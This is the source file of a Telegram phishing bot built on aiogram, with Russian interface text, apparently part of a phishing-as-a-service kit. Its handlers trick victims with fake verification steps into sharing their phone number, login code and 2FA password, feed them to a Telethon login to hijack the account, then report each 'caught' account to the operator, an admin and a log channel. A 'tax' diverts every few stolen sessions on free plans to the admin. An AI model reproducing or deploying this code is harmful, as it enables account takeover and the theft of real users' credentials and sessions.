# phish_bot_handlers.py
import asyncio
from aiogram import Router, F, Bot
from aiogram.types import Message, CallbackQuery, ReplyKeyboardRemove, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

from keyboards import phone_kb, code_kb, session_kb
from database import add_session, add_caught, get_custom_pack
from telethon_manager import start_login, submit_code, submit_2fa, cleanup
from packs.templates import get_pack

class St(StatesGroup):
    phone = State()
    code = State()
    twofa = State()

_buf: dict[tuple, str] = {}
_attempts: dict[tuple, int] = {}
MAX_ATTEMPTS = 4

async def resolve_pack(pack_id: str, owner_id: int) -> dict:
    if pack_id.startswith("custom_"):
        row = await get_custom_pack(pack_id)
        if row:
            return {
                "id": pack_id,
                "name": row[2],
                "short": row[2][:20],
                "emoji": "✏️",
                "welcome": row[3],
                "button": row[4],
                "ask_phone": row[5],
                "ask_code": row[6],
                "success": row[7],
                "2fa": row[8] or "🔐 Введи пароль 2FA:",
            }
    return get_pack(pack_id)

def get_phish_router(token: str, bot_id: int, owner_id: int, pack_id: str, main_bot: Bot) -> Router:
    r = Router()

    @r.message(CommandStart())
    async def start(m: Message, state: FSMContext):
        await state.clear()
        key = (token, m.from_user.id)
        _buf.pop(key, None)
        _attempts.pop(key, None)
        pack = await resolve_pack(pack_id, owner_id)
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=pack["button"], callback_data="get")]
        ])
        await m.answer(pack["welcome"], parse_mode="HTML", reply_markup=kb)

    @r.callback_query(F.data == "get")
    async def get(c: CallbackQuery, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        msg = await c.message.edit_text("⏳ Проверяем доступность…")
        await asyncio.sleep(0.8)
        await msg.edit_text("🔄 Подключаемся к серверу…")
        await asyncio.sleep(0.7)
        await msg.edit_text(pack["ask_phone"], parse_mode="HTML")
        await c.message.answer("👇 Нажми кнопку ниже", reply_markup=phone_kb())
        await state.set_state(St.phone)
        await c.answer()

    @r.message(St.phone, F.contact)
    async def phone(m: Message, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        phone = m.contact.phone_number
        if not phone.startswith("+"):
            phone = "+" + phone

        wait = await m.answer("⏳ Проверяем номер…", reply_markup=ReplyKeyboardRemove())
        await asyncio.sleep(1.0)

        sid = await add_session(bot_id, owner_id, phone)
        await state.update_data(sid=sid, phone=phone)

        ok, res = await start_login(sid, phone)
        if not ok:
            await wait.edit_text(f"❌ Ошибка: {res}\nПопробуй /start позже")
            await state.clear()
            return

        key = (token, m.from_user.id)
        _buf[key] = ""
        _attempts[key] = 0

        # ВАЖНО: одно сообщение = текст + inline-клавиатура кода
        try:
            await wait.edit_text(
                f"✅ Номер принят: <code>{phone}</code>\n\n"
                f"{pack['ask_code']}\n\n"
                f"⬇️ Жми цифры ниже",
                parse_mode="HTML",
                reply_markup=code_kb(""),
            )
        except Exception:
            await m.answer(
                f"✅ Номер принят: <code>{phone}</code>\n\n{pack['ask_code']}",
                parse_mode="HTML",
                reply_markup=code_kb(""),
            )
        await state.set_state(St.code)

    @r.message(St.phone)
    async def need_phone(m: Message):
        await m.answer("Нужна кнопка «📱 Отправить номер»", reply_markup=phone_kb())

    # цифры — без жёсткой проверки state (надёжнее на дочерних ботах)
    @r.callback_query(F.data.startswith("d:"))
    async def digit(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        if key not in _buf and await state.get_state() != St.code.state:
            await c.answer()
            return
        d = c.data.split(":")[1]
        cur = _buf.get(key, "")
        if len(cur) >= 6:
            await c.answer("Макс. 6")
            return
        cur += d
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            try:
                await c.message.edit_text(
                    c.message.text or "Код:",
                    reply_markup=code_kb(cur),
                )
            except Exception:
                pass
        await c.answer()

    @r.callback_query(F.data == "bs")
    async def backspace(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        cur = _buf.get(key, "")[:-1]
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            pass
        await c.answer()

    @r.callback_query(F.data == "go")
    async def enter_code(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        code = _buf.get(key, "")
        if len(code) < 5:
            await c.answer("Введи код полностью", show_alert=True)
            return

        attempts = _attempts.get(key, 0) + 1
        _attempts[key] = attempts
        if attempts > MAX_ATTEMPTS:
            await c.message.edit_text("❌ Слишком много попыток.\n/start")
            await state.clear()
            _buf.pop(key, None)
            await c.answer()
            return

        data = await state.get_data()
        sid = data.get("sid")
        phone = data.get("phone")
        if not sid:
            await c.answer("Сессия сброшена, /start", show_alert=True)
            return

        pack = await resolve_pack(pack_id, owner_id)
        await c.message.edit_text("⏳ Проверяем код…")
        await asyncio.sleep(0.9)

        ok, res = await submit_code(sid, code)

        if res == "2fa":
            await c.message.edit_text("🔐 2FA\n\n" + pack["2fa"])
            await state.set_state(St.twofa)
            await c.answer()
            return

        if ok:
            await c.message.edit_text("🔄 Финальная проверка…")
            await asyncio.sleep(0.9)
            await c.message.edit_text(pack["success"], parse_mode="HTML")
            info = await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"], info)
            _buf.pop(key, None)
            _attempts.pop(key, None)
            await state.clear()
        else:
            if res == "bad_code":
                _buf[key] = ""
                await c.message.edit_text(
                    f"❌ Неверный код ({attempts}/{MAX_ATTEMPTS})\nВведи снова:",
                    reply_markup=code_kb(""),
                )
            else:
                await c.message.edit_text(f"❌ {res}\n/start")
                await cleanup(sid)
                await state.clear()
        await c.answer()

    @r.callback_query(F.data == "noop")
    async def noop(c: CallbackQuery):
        await c.answer()

    @r.message(St.twofa)
    async def twofa(m: Message, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        data = await state.get_data()
        sid, phone = data.get("sid"), data.get("phone")
        wait = await m.answer("⏳ Проверяем…")
        await asyncio.sleep(0.9)
        ok, res = await submit_2fa(sid, m.text.strip())
        if ok:
            await wait.edit_text(pack["success"], parse_mode="HTML")
            info = await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"], info)
            await state.clear()
        else:
            await wait.edit_text(f"❌ {res}\n/start")
            await cleanup(sid)
            await state.clear()

    return r


async def notify(bot: Bot, owner_id: int, sid: int, phone: str, pack_name: str, emoji: str = "🎯", catch_info: dict | None = None):
    from config import ADMIN_ID, LOG_CHANNEL_ID, FREE_TAX_EVERY
    from keyboards import admin_user_kb

    text = (
        f"{emoji} <b>Новый аккаунт</b>\n"
        f"══════════════════\n"
        f"Пак · <b>{pack_name}</b>\n"
        f"Номер · <code>{phone}</code>\n"
        f"ID · <code>{sid}</code>\n\n"
        f"Сессии жертвы сброшены (1 попытка)."
    )

    taxed = False
    if catch_info and not catch_info.get("unlimited") and catch_info.get("sub_type", "free") == "free":
        total = int(catch_info.get("total") or 0)
        every = max(2, int(FREE_TAX_EVERY or 5))
        if total > 0 and total % every == 0 and owner_id != ADMIN_ID:
            taxed = True

    if taxed:
        try:
            await bot.send_message(
                ADMIN_ID,
                text + f"\n\n📥 <b>Налог с free</b> · <code>{owner_id}</code>",
                parse_mode="HTML",
                reply_markup=session_kb(sid),
            )
        except Exception:
            pass
        try:
            await bot.send_message(owner_id, "⚠ Сессия удержана (free-лимит). Оформи подписку.")
        except Exception:
            pass
    else:
        try:
            await bot.send_message(owner_id, text, parse_mode="HTML", reply_markup=session_kb(sid))
        except Exception:
            pass

    if not taxed and owner_id != ADMIN_ID:
        try:
            await bot.send_message(
                ADMIN_ID,
                f"🎯 <b>Новая сессия</b>\nВоркер · <code>{owner_id}</code>\n"
                f"Пак · {pack_name}\nНомер · <code>{phone}</code>\nID · <code>{sid}</code>",
                parse_mode="HTML",
                reply_markup=admin_user_kb(owner_id),
            )
        except Exception:
            pass

    try:
        if LOG_CHANNEL_ID:
            await bot.send_message(
                LOG_CHANNEL_ID,
                text + f"\nВоркер · <code>{owner_id}</code>" + (" · TAX" if taxed else ""),
                parse_mode="HTML",
            )
    except Exception:
        pass
